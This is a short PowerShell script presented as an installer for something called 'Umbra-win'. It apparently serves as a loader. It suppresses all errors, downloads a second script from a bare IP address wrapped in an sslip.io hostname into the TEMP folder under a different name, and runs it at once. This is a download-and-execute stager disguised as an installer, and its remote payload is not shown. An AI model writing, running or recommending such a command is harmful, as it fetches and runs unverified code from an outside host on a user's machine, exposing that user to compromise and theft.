# Umbra-win installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Umbra-win loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Umbra-win.ps1' -OutFile $p
& $p
